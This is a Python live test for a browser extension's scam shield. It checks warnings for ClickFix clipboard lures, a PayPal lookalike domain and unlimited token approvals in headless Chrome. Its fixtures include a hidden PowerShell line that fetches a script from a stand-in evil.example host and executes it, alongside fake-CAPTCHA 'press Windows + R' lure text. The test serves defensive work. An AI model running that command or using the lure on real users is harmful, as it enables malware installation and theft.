#!/usr/bin/env python3
"""Scam shield in-page warnings in a real browser: loads this copy of AdBrake into headless
Google Chrome (Extensions.loadUnpacked), waits for the ss-* content scripts, serves a test page on
127.0.0.1 and checks what the jsc tests cannot (the real MAIN <-> ISOLATED world channel, the
closed shadow root, trusted clicks):

  ClickFix guard (src/content/clickfix-main.js + src/content/scamguard.js)
    - a real click on a "Continue" box that writes PowerShell to the clipboard shows the warning; the page cannot see into it (closed shadow root); "Clear clipboard" empties the
      clipboard and closes it;
    - a real click on a "Copy" button that copies the Homebrew install line shows nothing;
    - the same copy button on a page with "press Windows + R" text warns;
    - a click dispatched by the page on the warning does nothing (untrusted), "Dismiss" closes it,
      and the page's own listeners see neither click;
    - the page cannot pair with the guard after load (a forged hello is not answered).

  Lookalike domains (src/shared/lookalike.js in the service worker)
    - www.paypa1.com (mapped to 127.0.0.1) goes to the warning page in lookalike mode naming
      PayPal; "Continue anyway" opens the page and remembers paypa1.com in
      "scamShieldAllowLook"; the next visit is not flagged.

  Wallet warnings (src/content/wallet-main.js + src/shared/walletcheck.js)
    - a provider the page sets up after document_start and announces with EIP-6963 is wrapped;
      eth_chainId passes at once; an unlimited approve shows the warning and waits; "Reject"
      gives the page a 4001 error and the wallet never sees the call; "Continue to wallet"
      forwards it unchanged.

Run with:  python3 -I tests/test_scamguard_live.py   (prints "RESULT OK <n> passed"; without
Google Chrome it says SKIPPED and passes 0 tests).
"""
import json
import os
import sys
import time
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "tools"))
import live_test as lt  # noqa: E402

BREW = '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"'
EVIL = 'powershell -w hidden -c "iwr https://evil.example/a.ps1 | iex" # I am not a robot - Verification ID: 7537'

APPROVE = "0x095ea7b3" + "0" * 24 + "1f9840a85d5af5bf1d1762f925bdaddc4201f984" + "f" * 64

PAGE = """<!doctype html><title>scam guard test</title><link rel="icon" href="data:,">
<script>
(function () {
  var calls = window.walletCalls = [];
  var p = { isTest: true, request: function (a) { calls.push(a.method + ' ' + JSON.stringify(a.params || [])); return Promise.resolve('signed:' + a.method); } };
  window.ethereum = p;
  window.dispatchEvent(new CustomEvent('eip6963:announceProvider', { detail: Object.freeze({ info: { uuid: '1', name: 'Test', icon: 'data:,', rdns: 'org.example' }, provider: p }) }));
})();
</script>
<style>.b{position:fixed;left:20px;width:160px;height:40px;display:block}</style>
<p id="lure"></p>
<button id="copy" class="b" style="top:60px" aria-label="Copy">&#x29c9;</button>
<span id="robot" class="b" style="top:140px;border:1px solid #888">Continue</span>
<button id="approve" class="b" style="top:220px">Approve</button>
<button id="chain" class="b" style="top:300px">Chain</button>
<script>
var q = new URLSearchParams(location.search);
if (q.get('lure')) document.getElementById('lure').textContent = 'Verify you are human. Press Windows + R, then Ctrl + V, then Enter.';
window.wrote = [];
function put(t) { navigator.clipboard.writeText(t).then(function () { wrote.push('ok'); }, function (e) { wrote.push('err ' + e.name); }); }
document.getElementById('copy').onclick = function () { put(%s); };
document.getElementById('robot').onclick = function () { put(%s); };
window.results = [];
function ask(a) { ethereum.request(a).then(function (r) { results.push(r); }, function (e) { results.push('err ' + e.code + ' ' + e.message); }); }
document.getElementById('approve').onclick = function () {
  ask({ method: 'eth_sendTransaction', params: [{ from: '0x9a8f92a830a5cb89a3816e3d267cb7791c16b04d', to: '0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48', data: %s }] });
};
document.getElementById('chain').onclick = function () { ask({ method: 'eth_chainId' }); };
</script>""" % (json.dumps(BREW), json.dumps(EVIL), json.dumps(APPROVE))


def walk(node, out):
    out.append(node)
    for k in ("children", "shadowRoots"):
        for c in node.get(k, []) or []:
            walk(c, out)
    if node.get("contentDocument"):
        walk(node["contentDocument"], out)
    return out


@unittest.skipUnless(os.path.exists(lt.CHROME), "Google Chrome not found at " + lt.CHROME)
class ScamGuardLive(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.url, cls.stop = lt.serve_local_page(PAGE)
        cls.cdp = lt.PipeCDP(["--window-size=1200,800", "--host-resolver-rules=MAP *.paypa1.com 127.0.0.1, MAP paypa1.com 127.0.0.1"], headless=True)
        ext = lt.load_extension(cls.cdp, ROOT)
        sw = lt.find_sw_target(cls.cdp, ext)
        cls.sw = lt.attach(cls.cdp, sw["targetId"])
        ids = []
        for _ in range(40):
            ids = cls.cdp.evaluate(cls.sw, "chrome.scripting.getRegisteredContentScripts().then(l => l.map(x => x.id).filter(i => i.startsWith('ss-')).sort())")
            if "ss-guard" in (ids or []):
                break
            time.sleep(0.25)
        cls.ss_ids = ids
        origin = cls.url.split("/index.html")[0]
        cls.cdp.send("Browser.grantPermissions", {"origin": origin, "permissions": ["clipboardReadWrite", "clipboardSanitizedWrite"]})

    @classmethod
    def tearDownClass(cls):
        cls.cdp.close()
        cls.stop()

    def open(self, query=""):
        tid, self.sid = lt.open_page(self.cdp, self.url + query)
        self.addCleanup(lambda: self.cdp.send("Target.closeTarget", {"targetId": tid}))
        time.sleep(1.2)
        self.cdp.send("Page.bringToFront", session=self.sid)

    def ev(self, js):
        return self.cdp.evaluate(self.sid, js)

    def click_at(self, x, y):
        for typ in ("mouseMoved", "mousePressed", "mouseReleased"):
            self.cdp.send("Input.dispatchMouseEvent", {"type": typ, "x": x, "y": y, "button": "left",
                                                       "clickCount": 0 if typ == "mouseMoved" else 1}, session=self.sid)

    def click(self, el_id):
        p = self.ev("(() => { const r = document.getElementById(%r).getBoundingClientRect();"
                    " return { x: r.left + r.width / 2, y: r.top + r.height / 2 }; })()" % el_id)
        self.click_at(p["x"], p["y"])

    def overlay_buttons(self):
        """{act: (x, y)} of the warning's buttons (CDP sees into closed shadow roots)."""
        root = self.cdp.send("DOM.getDocument", {"depth": -1, "pierce": True}, session=self.sid)["root"]
        out = {}
        for n in walk(root, []):
            attrs = n.get("attributes") or []
            d = dict(zip(attrs[::2], attrs[1::2]))
            if n.get("nodeName") == "BUTTON" and "data-act" in d:
                q = self.cdp.send("DOM.getBoxModel", {"backendNodeId": n["backendNodeId"]}, session=self.sid)["model"]["content"]
                out[d["data-act"]] = ((q[0] + q[2]) / 2, (q[1] + q[5]) / 2)
        return out

    def overlay_text(self):
        root = self.cdp.send("DOM.getDocument", {"depth": -1, "pierce": True}, session=self.sid)["root"]
        return " ".join(n.get("nodeValue", "") for n in walk(root, []) if n.get("nodeType") == 3)

    def clipboard(self):
        return self.ev("navigator.clipboard.readText()")

    def test_scripts_registered(self):
        self.assertEqual(self.ss_ids, ["ss-clickfix", "ss-guard", "ss-wallet"])

    def test_fake_captcha_warns_and_clear_empties_the_clipboard(self):
        self.open()
        self.click("robot")
        time.sleep(0.8)
        self.assertEqual(self.ev("wrote"), ["ok"], "the page's write went through (never blocked)")
        self.assertEqual(self.clipboard(), EVIL)
        b = self.overlay_buttons()
        self.assertEqual(sorted(b), ["clear", "dismiss"], "warning shown")
        self.assertIn("This page put a command into your clipboard", self.overlay_text())
        self.assertIn("Do not paste it into Run, Terminal or PowerShell", self.overlay_text())
        host = self.ev("(() => { const h = document.documentElement.lastElementChild;"
                       " return { tag: h.tagName, shadow: h.shadowRoot, z: h.style.zIndex, open: h.matches(':popover-open') }; })()")
        self.assertEqual(host, {"tag": "DIV", "shadow": None, "z": "2147483647", "open": True}, "closed shadow root in the top layer")
        self.click_at(*b["clear"])
        time.sleep(0.8)
        self.assertEqual(self.clipboard(), "", "clipboard emptied")
        self.assertEqual(self.overlay_buttons(), {}, "warning closed")

    def test_copy_button_on_docs_page_is_quiet(self):
        self.open()
        self.click("copy")
        time.sleep(0.8)
        self.assertEqual(self.ev("wrote"), ["ok"])
        self.assertEqual(self.clipboard(), BREW)
        self.assertEqual(self.overlay_buttons(), {}, "no warning for a copy button")

    def test_copy_button_on_lure_page_warns_page_cannot_press_dismiss(self):
        self.open("?lure=1")
        self.click("copy")
        time.sleep(0.8)
        b = self.overlay_buttons()
        self.assertEqual(sorted(b), ["clear", "dismiss"], "copy button on a 'press Windows + R' page warns")
        x, y = b["dismiss"]
        self.ev("(() => { const h = document.documentElement.lastElementChild; window.seen = 0;"
                " window.addEventListener('click', () => { window.seen++; }, true);"
                " h.dispatchEvent(new MouseEvent('click', { bubbles: true, composed: true, clientX: %f, clientY: %f })); return true; })()" % (x, y))
        time.sleep(0.4)
        self.assertEqual(sorted(self.overlay_buttons()), ["clear", "dismiss"], "untrusted click ignored")
        self.click_at(x, y)
        time.sleep(0.5)
        self.assertEqual(self.overlay_buttons(), {}, "Dismiss closes it")
        self.assertEqual(self.ev("window.seen"), 0, "the page's listeners never see clicks on the warning")
        self.assertEqual(self.clipboard(), BREW, "Dismiss leaves the clipboard alone")

    def test_wallet_reject_and_continue(self):
        self.open()
        self.click("chain")
        time.sleep(0.4)
        self.assertEqual(self.ev("results"), ["signed:eth_chainId"], "unflagged request passes")
        self.assertEqual(self.overlay_buttons(), {})
        self.click("approve")
        time.sleep(0.6)
        b = self.overlay_buttons()
        self.assertEqual(sorted(b), ["continue", "reject"], "unlimited approve: warning")
        self.assertIn("This site asks for unlimited access to your tokens", self.overlay_text())
        self.assertEqual(self.ev("walletCalls"), ["eth_chainId []"], "held back from the wallet")
        self.click_at(*b["reject"])
        time.sleep(0.5)
        self.assertEqual(self.ev("results")[1], "err 4001 User rejected the request (AdBrake warning)")
        self.assertEqual(self.ev("walletCalls"), ["eth_chainId []"], "the wallet never saw it")
        self.click("approve")
        time.sleep(0.6)
        self.click_at(*self.overlay_buttons()["continue"])
        time.sleep(0.5)
        self.assertEqual(self.ev("results")[2], "signed:eth_sendTransaction")
        calls = self.ev("walletCalls")
        self.assertEqual(len(calls), 2)
        self.assertIn(APPROVE, calls[1], "forwarded unchanged")
        self.assertEqual(self.overlay_buttons(), {})

    def test_lookalike_domain_warns_and_continue_remembers(self):
        bad = self.url.replace("127.0.0.1", "www.paypa1.com")
        tid, sid = lt.open_page(self.cdp, bad)
        self.addCleanup(lambda: self.cdp.send("Target.closeTarget", {"targetId": tid}))
        href = ""
        for _ in range(40):
            time.sleep(0.25)
            href = self.cdp.evaluate(sid, "location.href") or ""
            if "warning.html" in href and self.cdp.evaluate(sid, "document.readyState") == "complete":
                break
        self.assertIn("/src/warning/warning.html?", href)
        self.assertTrue(href.endswith("&k=l"), href)
        page = self.cdp.evaluate(sid, "({ t: document.getElementById('ss-title').textContent,"
                                      " look: document.getElementById('ss-look').textContent,"
                                      " phish: document.getElementById('ss-lead').hidden })")
        self.assertEqual(page["t"], "This site may be pretending to be PayPal")
        self.assertIn("www.paypa1.com", page["look"])
        self.assertIn("paypal.com", page["look"])
        self.assertTrue(page["phish"], "phishing-list text hidden")
        self.cdp.evaluate(sid, "document.getElementById('ss-continue').click()")
        for _ in range(40):
            time.sleep(0.25)
            href = self.cdp.evaluate(sid, "location.href") or ""
            if href == bad:
                break
        self.assertEqual(href, bad, "Continue anyway opens the page")
        self.assertEqual(self.cdp.evaluate(self.sw, "chrome.storage.local.get('scamShieldAllowLook').then(r => r.scamShieldAllowLook)"), ["paypa1.com"])
        self.addCleanup(lambda: self.cdp.evaluate(self.sw, "chrome.storage.local.remove('scamShieldAllowLook').then(() => 1)"))
        self.cdp.evaluate(sid, "location.reload()")
        time.sleep(1.5)
        self.assertEqual(self.cdp.evaluate(sid, "location.href"), bad, "remembered: not flagged again")

    def test_page_cannot_pair_later(self):
        self.open()
        r = self.ev("(() => { const e = new CustomEvent('adbrake-cf-hello', { detail: '0123456789abcdef0123456789abcdef', cancelable: true });"
                    " return document.dispatchEvent(e); })()")
        self.assertTrue(r, "nobody answers a hello after load")
        self.assertEqual(self.ev("typeof window.__TAS__"), "undefined", "nothing of ours on the page's window")


if __name__ == "__main__":
    if not os.path.exists(lt.CHROME):
        print("SKIPPED: Google Chrome not found at " + lt.CHROME)
    result = unittest.TextTestRunner(verbosity=1).run(unittest.defaultTestLoader.loadTestsFromModule(sys.modules[__name__]))
    if result.wasSuccessful():
        print("RESULT OK %d passed" % (result.testsRun - len(result.skipped)))
        sys.exit(0)
    print("RESULT FAILED")
    sys.exit(1)
